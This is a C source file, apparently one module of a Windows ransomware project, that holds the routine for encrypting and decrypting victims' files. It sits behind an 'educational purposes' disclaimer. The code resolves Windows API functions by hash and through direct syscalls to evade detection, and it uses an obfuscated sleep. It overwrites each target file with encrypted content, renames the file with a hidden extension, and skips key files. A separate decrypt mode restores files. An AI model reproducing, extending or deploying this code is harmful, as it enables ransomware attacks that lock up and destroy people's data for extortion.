/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#include "fops_internal.h"
#include "fops_log.h"
#include "../crypto.h"
#include "../ncrypt/resolver.h"
#include "../ncrypt/syscall.h"
#include "../ncrypt/obfsleep.h"
#include <string.h>

extern bool FopsIsKeyFilePath(const char *path);


typedef HANDLE (WINAPI *tCreateFileA)(
    LPCSTR, DWORD, DWORD, LPSECURITY_ATTRIBUTES, DWORD, DWORD, HANDLE);
typedef DWORD  (WINAPI *tGetFileSize)(HANDLE, LPDWORD);
typedef BOOL   (WINAPI *tReadFile)(HANDLE, LPVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef BOOL   (WINAPI *tWriteFile)(HANDLE, LPCVOID, DWORD, LPDWORD, LPOVERLAPPED);
typedef LPVOID (WINAPI *tVirtualAlloc)(LPVOID, SIZE_T, DWORD, DWORD);
typedef BOOL   (WINAPI *tVirtualFree)(LPVOID, SIZE_T, DWORD);
typedef BOOL   (WINAPI *tDeleteFileA)(LPCSTR);
typedef BOOL   (WINAPI *tSetFileAttributesA)(LPCSTR, DWORD);
typedef BOOL   (WINAPI *tMoveFileExA)(LPCSTR, LPCSTR, DWORD);
typedef NTSTATUS (NTAPI *tNtClose)(HANDLE);


#define FIO_PICK(hash, sysc_fn, type) \
    (SyscIsAvailable(hash) ? (type)(void *)(sysc_fn) \
                           : (type)(void *)RslrResolve(H_MOD_NTDLL, hash))

static FARPROC FioResolveK32(DWORD funcHash) {
    FARPROC p = RslrResolve(H_MOD_KERNEL32, funcHash);
    if (!p) p = RslrResolve(H_MOD_KERNELBASE, funcHash);
    return p;
}


typedef struct {
    tCreateFileA        CreateFile;
    tGetFileSize        GetFileSize;
    tReadFile           ReadFile;
    tWriteFile          WriteFile;
    tVirtualAlloc       VAlloc;
    tVirtualFree        VFree;
    tDeleteFileA        DeleteFile;
    tSetFileAttributesA SetFileAttr;
    tMoveFileExA        MoveFileEx;
    tNtClose            Close;
    volatile LONG       ready;
} FIO_API;

static FIO_API g_fio = {0};

static bool FioEnsureResolved(void) {
    if (g_fio.ready) return true;

    g_fio.CreateFile  = (tCreateFileA)(void *)FioResolveK32(H_FN_CREATEFILEA);
    g_fio.GetFileSize = (tGetFileSize)(void *)FioResolveK32(H_FN_GETFILESIZE);
    g_fio.ReadFile    = (tReadFile)(void *)FioResolveK32(H_FN_READFILE);
    g_fio.WriteFile   = (tWriteFile)(void *)FioResolveK32(H_FN_WRITEFILE);
    g_fio.VAlloc      = (tVirtualAlloc)(void *)FioResolveK32(H_FN_VIRTUALALLOC);
    g_fio.VFree       = (tVirtualFree)(void *)FioResolveK32(H_FN_VIRTUALFREE);
    g_fio.DeleteFile  = (tDeleteFileA)(void *)FioResolveK32(H_FN_DELETEFILEA);
    g_fio.SetFileAttr = (tSetFileAttributesA)(void *)FioResolveK32(H_FN_SETFILEATTRIBUTESA);
    g_fio.MoveFileEx  = (tMoveFileExA)(void *)FioResolveK32(H_FN_MOVEFILEEXA);
    g_fio.Close       = FIO_PICK(H_FN_NTCLOSE, SyscNtClose, tNtClose);

    if (!g_fio.CreateFile || !g_fio.GetFileSize || !g_fio.ReadFile ||
        !g_fio.WriteFile  || !g_fio.VAlloc      || !g_fio.VFree   ||
        !g_fio.DeleteFile || !g_fio.SetFileAttr  || !g_fio.MoveFileEx ||
        !g_fio.Close) {
        MiseryLog(MISERY_LOG_ERROR, "FileOps: Failed to resolve I/O functions");
        return false;
    }

    InterlockedExchange(&g_fio.ready, 1);
    return true;
}


void FopsProcessFileIO(FILEOPS_CTX *ctx, const char *narrowPath) {
    HANDLE hFile = INVALID_HANDLE_VALUE;
    BYTE *buf = NULL, *plaintext = NULL;
    DWORD bufSize = 0, fs = 0;
    bool success = false;

    if (!FioEnsureResolved()) goto cleanup;

    if (!ctx->config.decryptMode && FopsIsKeyFilePath(narrowPath)) {
        success = true;
        EnterCriticalSection(&ctx->statsLock); ctx->stats.filesSucceeded++; LeaveCriticalSection(&ctx->statsLock);
        goto cleanup;
    }

    hFile = g_fio.CreateFile(narrowPath, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL | FILE_FLAG_SEQUENTIAL_SCAN, NULL);
    if (hFile == INVALID_HANDLE_VALUE) goto cleanup;

    fs = g_fio.GetFileSize(hFile, NULL);
    if (fs == INVALID_FILE_SIZE) { g_fio.Close(hFile); hFile = INVALID_HANDLE_VALUE; goto cleanup; }
    if (fs == 0) {
        g_fio.Close(hFile); hFile = INVALID_HANDLE_VALUE;
        success = true;
        EnterCriticalSection(&ctx->statsLock); ctx->stats.filesSucceeded++; LeaveCriticalSection(&ctx->statsLock);
        goto cleanup;
    }

    if (ctx->config.decryptMode) {
        bufSize = fs;
        buf = (BYTE *)g_fio.VAlloc(NULL, bufSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!buf) goto cleanup;

        DWORD rd = 0;
        if (!g_fio.ReadFile(hFile, buf, fs, &rd, NULL) || rd != fs) goto cleanup;
        g_fio.Close(hFile); hFile = INVALID_HANDLE_VALUE;

        DWORD maxPlainCap = fs;
        plaintext = (BYTE *)g_fio.VAlloc(NULL, maxPlainCap, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!plaintext) goto cleanup;

        DWORD decLen = 0;
        if (DecryptBuffer(ctx->config.crypto_ctx, buf, fs, plaintext, &decLen) != CRYPTO_SUCCESS) goto cleanup;

        char origPath[FILEOPS_MAX_PATH];
        strncpy(origPath, narrowPath, sizeof(origPath) - 1); origPath[sizeof(origPath) - 1] = '\0';
        char *encPos = NULL;
        char _ee[ENC_EXT_LEN + 1]; FopsGetEncExt(_ee);
        for (char *p = origPath; *p; p++) { if (*p == '.' && _strnicmp(p, _ee, ENC_EXT_LEN) == 0) encPos = p; }
        SecureZeroMemory(_ee, sizeof(_ee));

        if (!encPos || encPos[ENC_EXT_LEN] != '\0') {
            MiseryLog(MISERY_LOG_ERROR, "FileOps: Invalid suffix in decrypt path: %s", narrowPath);
            goto cleanup;
        }
        *encPos = '\0';

        char tmpPath[FILEOPS_MAX_PATH];
        size_t pathLen = strlen(origPath);
        if (pathLen > FILEOPS_MAX_PATH - 5) goto cleanup;
        memcpy(tmpPath, origPath, pathLen); memcpy(tmpPath + pathLen, ".tmp", 5);

        HANDLE hWrite = g_fio.CreateFile(tmpPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL | FILE_FLAG_SEQUENTIAL_SCAN, NULL);
        if (hWrite == INVALID_HANDLE_VALUE) goto cleanup;

        DWORD wr = 0; BOOL writeOk = g_fio.WriteFile(hWrite, plaintext, decLen, &wr, NULL);
        g_fio.Close(hWrite);
        if (!writeOk || wr != decLen) { g_fio.DeleteFile(tmpPath); goto cleanup; }

        g_fio.SetFileAttr(origPath, FILE_ATTRIBUTE_NORMAL);
        if (!g_fio.MoveFileEx(tmpPath, origPath, MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH)) { g_fio.DeleteFile(tmpPath); goto cleanup; }

        g_fio.SetFileAttr(narrowPath, FILE_ATTRIBUTE_NORMAL);
        BOOL deleted = g_fio.DeleteFile(narrowPath);
        if (!deleted) {
            ObfSleep(100);
            deleted = g_fio.DeleteFile(narrowPath);
        }
        if (!deleted) {
            g_fio.MoveFileEx(narrowPath, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);
            MiseryLog(MISERY_LOG_WARN, "FileOps: Decrypt OK but .encrypted not removed (locked): %s", narrowPath);
        }

        success = true;
        EnterCriticalSection(&ctx->statsLock); ctx->stats.bytesProcessed += fs; ctx->stats.filesSucceeded++; LeaveCriticalSection(&ctx->statsLock);

    } else {
        bufSize = CRYPTO_REQUIRED_CAPACITY(fs);
        buf = (BYTE *)g_fio.VAlloc(NULL, bufSize, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!buf) goto cleanup;

        plaintext = (BYTE *)g_fio.VAlloc(NULL, fs, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!plaintext) goto cleanup;

        DWORD rd = 0;
        if (!g_fio.ReadFile(hFile, plaintext, fs, &rd, NULL) || rd != fs) goto cleanup;
        g_fio.Close(hFile); hFile = INVALID_HANDLE_VALUE;

        DWORD encLen = 0;
        CRYPTO_ERROR cerr = EncryptBuffer(ctx->config.crypto_ctx, plaintext, rd, buf, &encLen, bufSize);
        SecureZeroMemory(plaintext, fs); g_fio.VFree(plaintext, 0, MEM_RELEASE); plaintext = NULL;
        if (cerr != CRYPTO_SUCCESS) goto cleanup;

        char tmpPath[FILEOPS_MAX_PATH];
        size_t pathLen = strlen(narrowPath);
        if (pathLen > FILEOPS_MAX_PATH - 5) goto cleanup;
        memcpy(tmpPath, narrowPath, pathLen); memcpy(tmpPath + pathLen, ".tmp", 5);

        HANDLE hWrite = g_fio.CreateFile(tmpPath, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL | FILE_FLAG_SEQUENTIAL_SCAN, NULL);
        if (hWrite == INVALID_HANDLE_VALUE) goto cleanup;

        DWORD wr = 0; BOOL writeOk = g_fio.WriteFile(hWrite, buf, encLen, &wr, NULL);
        g_fio.Close(hWrite);
        if (!writeOk || wr != encLen) { g_fio.DeleteFile(tmpPath); goto cleanup; }

        g_fio.SetFileAttr(narrowPath, FILE_ATTRIBUTE_NORMAL);
        if (!g_fio.MoveFileEx(tmpPath, narrowPath, MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH)) { g_fio.DeleteFile(tmpPath); goto cleanup; }

        char encPath[FILEOPS_MAX_PATH];
        size_t encPathLen = strlen(narrowPath);
        if (encPathLen > FILEOPS_MAX_PATH - ENC_EXT_LEN - 1) goto cleanup;
        char _ee2[ENC_EXT_LEN + 1]; FopsGetEncExt(_ee2);
        memcpy(encPath, narrowPath, encPathLen); memcpy(encPath + encPathLen, _ee2, ENC_EXT_LEN); encPath[encPathLen + ENC_EXT_LEN] = '\0';
        SecureZeroMemory(_ee2, sizeof(_ee2));

        g_fio.SetFileAttr(narrowPath, FILE_ATTRIBUTE_NORMAL);
        if (!g_fio.MoveFileEx(narrowPath, encPath, MOVEFILE_REPLACE_EXISTING | MOVEFILE_WRITE_THROUGH)) {
            if (!g_fio.MoveFileEx(narrowPath, encPath, 0)) {
                MiseryLog(MISERY_LOG_ERROR, "FileOps: Critical rename failed, data preserved in: %s", narrowPath);
            }
            goto cleanup;
        }

        success = true;
        EnterCriticalSection(&ctx->statsLock); ctx->stats.bytesProcessed += fs; ctx->stats.filesSucceeded++; LeaveCriticalSection(&ctx->statsLock);
    }

cleanup:
    if (!success) {
        EnterCriticalSection(&ctx->statsLock); ctx->stats.filesFailed++; ctx->stats.lastSystemError = GetLastError(); LeaveCriticalSection(&ctx->statsLock);
    }
    if (buf) { SecureZeroMemory(buf, bufSize); g_fio.VFree(buf, 0, MEM_RELEASE); }
    if (plaintext) { SecureZeroMemory(plaintext, fs > 0 ? fs : 4096); g_fio.VFree(plaintext, 0, MEM_RELEASE); }
    if (hFile != INVALID_HANDLE_VALUE) g_fio.Close(hFile);
}
